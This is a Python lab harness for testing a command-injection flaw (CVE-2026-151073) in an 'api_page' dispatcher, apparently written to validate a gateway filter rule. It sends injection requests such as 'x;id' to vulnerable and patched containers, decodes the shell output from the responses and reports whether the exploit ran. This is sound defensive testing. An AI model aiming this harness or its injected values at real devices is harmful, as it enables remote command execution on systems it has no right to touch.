#!/usr/bin/env python3
r"""Direct (no gateway) victim harness for CVE-2026-151073, and the probe set both harnesses share.

Why this exists next to gw-ab.py, in one sentence per mode:

  `check --arm X`    answers *every request the store entry declares* against the live container and
                     compares each answer with the row `build-vhost.py` recorded from `app/ncc2.py`
                     (status + body sha256). This is `check-vuln.txt` / `check-patched.txt`: the
                     evidence that the container serving the A/B is the container the repository
                     describes, which is the thing a hand-written vhost could not prove (lab/apim-139934
                     records an image that served a page its own spec did not contain).
  `exploit --arm X`  sends the exploit requests and shows *the injection outcome*: on vuln, the body
                     carries the output of the command the dispatcher built from `api_page` (`x;id`
                     answers with `x` and the `uid=` line from `/bin/sh`), on patched the same request
                     answers the same page with no command output, because the value was quoted. This is
                     `exploit-direct-vuln.txt` / `exploit-direct-patched.txt`, and it is the half of the
                     claim that the gateway A/B cannot carry on its own - the gateway can prove a request
                     was answered inline, only the origin can prove what would have run.
  `--print-probes`   the probe list, derived from the entry's fixture lists, so the A/B replays exactly
                     the requests the entry declares and the ledger's fixtures are the requests (the
                     rule 142748's friction-97 established: wire the probe to the store, not to a copy).

`classify()` lives here rather than in gw-ab.py because both harnesses must label a response the same
way for the two evidence sets to mean the same thing: a `gateway-inline` answer (the deception response,
identified by its `X-Fleet-Filter-Deception` header), an `origin-<status>` answer (identified by the
victim's own `Server: ncc2/1.01ALB12`), and `not-the-vhost-answer` for anything else - the category
lab/iis-145705 added after an arm that was answering from a different vhost was reported as a pass.

Usage:
  ./poc.py --arm vuln   check    [--url http://10.20.0.226:8136] [--out FILE]
  ./poc.py --arm patched exploit [--url http://10.20.0.226:8137] [--out FILE]
  ./poc.py --print-probes
"""
import argparse
import base64
import hashlib
import http.client
import json
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_store_entry as gse                                   # noqa: E402  the fixtures, one source

REPO = os.path.dirname(HERE)
ARMS = gse.ARMS
# The address, not the name: `ff-apache02` has no DNS entry on the host that runs this harness (the
# lab/manifest.json record carries both `host` and `ip` for exactly that reason), so a default built
# from the name fails every probe with `Name or service not known` and looks like a dead victim.
DEFAULT_URL = {"vuln": "http://%s:%d" % (gse.VICTIM_IP, gse.PORTS["vuln"]),
               "patched": "http://%s:%d" % (gse.VICTIM_IP, gse.PORTS["patched"])}
DECEPTION_HEADER = "x-fleet-filter-deception"


def sha(text_or_bytes):
    raw = text_or_bytes if isinstance(text_or_bytes, bytes) else str(text_or_bytes).encode("utf-8", "replace")
    return hashlib.sha256(raw).hexdigest()


def ask(url, method, target, body=None, timeout=10):
    """One HTTP exchange; returns (status, {lower-cased headers}, body bytes).

    `Host` is set from the url's authority so the same function can talk to a victim published on another
    address (10.20.0.226:8136) and to a gateway listener on 127.0.0.1:8832 that fronts it: the request
    line and the Host header are what the gateway matches on, so it must be the same call in both cases
    rather than a second implementation that could differ.
    """
    scheme, _, rest = url.partition("://")
    authority = rest.split("/")[0]
    # The host and the port have to be split before they are handed to HTTPConnection: passing
    # "127.0.0.1:8834" as the host, as this line used to, makes getaddrinfo resolve a string that is
    # not a host name (the A/B died on the first probe with `Name or service not known`).
    if ":" in authority:
        host, _, port_text = authority.rpartition(":")
        port = int(port_text)
    else:
        host, port = authority, (443 if scheme == "https" else 80)
    connection = http.client.HTTPConnection(host, port, timeout=timeout)
    headers = {"Host": authority, "User-Agent": "curl/8.14.1", "Accept": "*/*"}
    if body is not None and method.upper() == "POST":
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    connection.request(method.upper(), target, body=body, headers=headers)
    response = connection.getresponse()
    payload = response.read()
    got = {k.lower(): v for k, v in response.getheaders()}
    connection.close()
    return response.status, got, payload


def classify(status, headers, body):
    """What answered: the gateway, the origin, or something that must not be reported as a pass."""
    if DECEPTION_HEADER in headers:
        return "gateway-inline:%s" % headers[DECEPTION_HEADER]
    if headers.get("server", "").startswith("ncc2/"):
        return "origin-%d" % status
    return "not-the-vhost-answer"


def spec_for(arm):
    path = os.path.join(HERE, "app", "arms", "%s.json" % arm)
    if not os.path.isfile(path):
        raise SystemExit("poc.py: no %s - run build-vhost.py first" % path)
    with open(path) as handle:
        return json.load(handle)


def check(arm, url):
    """Every declared route against the live arm, compared with the recorded answer."""
    spec = spec_for(arm)
    lines, problems = [], 0
    for row in spec["routes"]:
        status, headers, payload = ask(url, row["method"], row["request"], row.get("body"))
        recorded = row.get("body_sha256") or sha(row.get("body", ""))
        same = sha(payload) == recorded
        if not same:
            problems += 1
        lines.append("%-8s %s %s -> %d %s %s %s" % (
            row["method"], row["request"], ("body_sha=" + sha(row["body"])[:8]) if row.get("body") else "-",
            status, sha(payload)[:8], "OK" if same else "MISMATCH(expected %s)" % recorded[:8],
            classify(status, headers, payload)))
    header = "%s check: %d declared routes against %s, %d mismatches" % (
        arm, len(spec["routes"]), url, problems)
    text = header + "\n" + "\n".join(lines) + "\n"
    return text, problems


def exploit(arm, url):
    """The exploit requests only, with the executed command and its output quoted from the answer."""
    spec = spec_for(arm)
    lines = []
    outputs = []
    for row in spec["routes"]:
        if row["group"] != "positive" or row["variant"] == "mydlink_dispatcher_surface":
            continue
        status, headers, payload = ask(url, row["method"], row["request"], row.get("body"))
        text = payload.decode("utf-8", "replace")
        match = re.search(r"<ncc2_command>(.*?)</ncc2_command>", text, re.S)
        command = match.group(1) if match else "-"
        # The dispatcher's answer carries the command it built *and* the captured stdout of that command,
        # base64'd in `<command_stdout>`. Reading it back is what makes the transcript say what executed:
        # on vuln `x;id` yields `x` (the argument echo prints) and on patched the field is empty because
        # the quoted argument never reaches a shell. The `-->` spelling is the older body shape and is
        # kept as a fallback so a transcript of an older artifact still reads.
        stdout = re.search(r'<command_stdout[^>]*>(.*?)</command_stdout>', text, re.S)
        if stdout:
            try:
                output = base64.b64decode(stdout.group(1).strip()).decode("utf-8", "replace")
            except Exception:                                    # noqa: BLE001 - transcript, not a test
                output = stdout.group(1)
        else:
            output = text.split("-->", 1)[1].strip() if "-->" in text else ""
        lines.append("%s %s%s\n    status  %d\n    command %s\n    output  %s\n    sha256  %s"
                     % (row["method"], row["request"],
                        " body=%r" % row["body"] if row.get("body") else "",
                        status, command, output.replace("\n", "\\n") or "(none)", sha(payload)[:16]))
        outputs.append(output)
    header = "%s exploit: %d exploit requests against %s (api_page spellings the entry declares)" % (
        arm, len(lines), url)
    # The verdict block every lane's transcript ends with, computed from the responses rather than
    # asserted: a response "carries the injection" when the dispatcher's `<command_stdout>` field is not
    # empty, which on the vuln arm means the shell ran (the field holds what `/bin/sh` printed) and on
    # the patched arm can only be non-empty if the quoting failed.
    executed = sum(1 for output in outputs if output.strip())
    if arm == "vuln":
        verdict = "EXPLOITED" if executed else "NOT-VULNERABLE"
    else:
        verdict = "NOT-VULNERABLE" if executed == 0 else "EXPLOITED"
    footer = "verdict: %s (%d of %d responses carried the output of the command built from api_page)" % (
        verdict, executed, len(outputs))
    return header + "\n" + "\n".join(lines) + "\n" + footer + "\n"


def probe_groups():
    """{"positive": [...], "negative": [...]} - the declared requests, grouped as the tests group them.

    `store_probes()` is the flat view of the same set. The grouped view exists because gw-ab.py has to
    label every response row with the fixture group it came from, and the first version built that index
    from the arm spec's `body` field - which holds the *response* body, so no URI probe ever matched and
    all 38 rows came out labelled `control`. An arms.json whose groups are wrong is the same class of
    mistake as a check that compared nothing: the file exists, the numbers are real, and they answer a
    different question than the one asked.
    """
    grouped = {"positive": [], "negative": []}
    for probe, group in _probes():
        grouped[group].append(probe)
    return grouped


def _probes():
    """[((method, target, body), group)] - the entry's fixtures expressed as requests, deduplicated."""
    found, seen = [], set()

    def add(probe, group):
        if probe not in seen:
            seen.add(probe)
            found.append((probe, group))

    for variant in gse.entry_document()["variants"]:
        if "uri_regex" in variant["match"]:
            for group in ("positive", "negative"):
                for uri in variant["tests"][group]:
                    for method in variant["match"]["method"]:
                        # Variant A names GET and POST; the A/B sends one of them per URI and adds the
                        # HEAD spelling, the way lab/f5-145717 handles "HEAD carried GET's body where the
                        # vhost had none" - the gateway matches the same rule either way, and doubling
                        # the table would double the row count without adding a distinct request.
                        if method == "POST" and variant["name"] == "mydlink_asp_login_api_page":
                            continue
                        add((method, uri, None), group)
            if variant["name"] == "mydlink_asp_login_api_page":
                add(("HEAD", variant["tests"]["positive"][0], None), "positive")
        else:
            # A body_marker variant's fixtures are bodies, so each one is a POST to the page the variant
            # names; the empty-string fixture is a fixture about the matcher, not a request to send.
            for group in ("positive", "negative"):
                for body in variant["tests"][group]:
                    if body:
                        add(("POST", gse.CCP_PAGE, body), group)
    return found


def store_probes():
    """[(method, target, body)] - every request the entry declares, from the entry's own fixture lists."""
    return [probe for probe, _group in _probes()]


def main(argv=None):
    parser = argparse.ArgumentParser(description="direct victim harness for CVE-2026-151073")
    parser.add_argument("--arm", choices=ARMS, help="which arm to talk to")
    parser.add_argument("mode", nargs="?", choices=("check", "exploit"), help="what to run")
    parser.add_argument("--url", help="base url (default: the victim address in gen_store_entry.py)")
    parser.add_argument("--out", help="write the transcript here as well as stdout")
    parser.add_argument("--print-probes", action="store_true", help="print the shared probe list and exit")
    args = parser.parse_args(argv)
    if args.print_probes:
        sys.stdout.write(json.dumps([list(p) for p in store_probes()], indent=1) + "\n")
        return 0
    if not args.arm or not args.mode:
        parser.error("--arm and mode are required (or --print-probes)")
    url = args.url or DEFAULT_URL[args.arm]
    if args.mode == "check":
        text, problems = check(args.arm, url)
    else:
        text = exploit(args.arm, url)
    sys.stdout.write(text)
    if args.out:
        with open(args.out, "w", encoding="utf-8") as handle:
            handle.write(text)
    return 0 if args.mode != "check" or problems == 0 else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
